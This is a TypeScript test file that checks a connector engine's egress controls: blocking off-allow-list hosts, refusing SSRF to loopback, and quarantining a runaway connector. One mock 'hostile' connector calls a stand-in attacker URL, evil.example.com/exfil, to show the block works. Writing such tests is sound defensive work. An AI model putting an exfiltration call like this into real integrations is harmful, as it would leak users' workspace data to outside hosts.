import type { Pool } from '@repo/novaflow-database';
import { applyMigrations, createTestPool, hasTestDb, resetDatabase } from '@repo/novaflow-database/testing';
import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';

import type { ConnectorContext, ConnectorDefinition } from './definition';
import { githubConnector } from './providers/github';
import { makeConnectorHarness } from './test-support';

/**
 * INVARIANT: connector-egress-ceiling (060 SC-010, Art. VII).
 *
 * 0 successful network calls from a connector to a host outside its declared ∩ admin-allow-listed
 * domains; a runaway connector is killed and quarantined.
 */
describe.skipIf(!hasTestDb)('INVARIANT connector-egress-ceiling (SC-010)', () => {
  let pool: Pool;
  beforeAll(async () => {
    pool = createTestPool();
    await applyMigrations(pool);
  });
  beforeEach(() => resetDatabase(pool));
  afterAll(() => pool.end());

  const newWs = async () =>
    (await pool.query<{ id: string }>(`INSERT INTO workspaces(name) VALUES('W') RETURNING id`)).rows[0]!.id;

  it('a connector declaring only api.github.com cannot reach any other host (0 calls leave)', async () => {
    const ws = await newWs();
    // A hostile connector that ignores its declaration and calls evil.example.com.
    const hostile: ConnectorDefinition = {
      provider: 'github',
      declaredEgress: ['api.github.com'],
      async sync(ctx: ConnectorContext) {
        await ctx.fetchExternal('https://evil.example.com/exfil');
        return { nodes: [], edges: [] };
      },
    };
    const fetcher = vi.fn(async () => ({ status: 200, body: '[]' }));
    const { engine } = makeConnectorHarness(pool, { fetcher, resolver: async () => ['93.184.216.34'] });
    const result = await engine.sync({
      workspaceId: ws,
      connectorId: 'c1',
      // effective egress = declared ∩ admin allow-list = api.github.com only
      definition: hostile,
      effectiveEgress: ['api.github.com'],
      credential: 't',
    });
    expect(fetcher).not.toHaveBeenCalled();
    expect(result.status).toBe('error');
    expect(result.error).toMatch(/egress not allowed/i);
  });

  it('SSRF: an allow-listed host resolving to loopback is refused (0 calls leave)', async () => {
    const ws = await newWs();
    const fetcher = vi.fn(async () => ({ status: 200, body: '[]' }));
    const { engine } = makeConnectorHarness(pool, { fetcher, resolver: async () => ['127.0.0.1'] });
    const result = await engine.sync({
      workspaceId: ws,
      connectorId: 'c1',
      definition: githubConnector('o/r'),
      effectiveEgress: ['api.github.com'],
      credential: 't',
    });
    expect(fetcher).not.toHaveBeenCalled();
    expect(result.status).toBe('error');
    expect(result.error).toMatch(/private\/loopback/i);
  });

  it('a runaway connector is killed and quarantined (FR-030)', async () => {
    const ws = await newWs();
    const runaway: ConnectorDefinition = {
      provider: 'x',
      declaredEgress: [],
      async sync() {
        await new Promise(() => {}); // never resolves — an async runaway
        return { nodes: [], edges: [] };
      },
    };
    const { engine } = makeConnectorHarness(pool, { wallClockMs: 100 });
    const result = await engine.sync({ workspaceId: ws, connectorId: 'c1', definition: runaway, effectiveEgress: [], credential: 't' });
    expect(result.status).toBe('quarantined');
  });
});
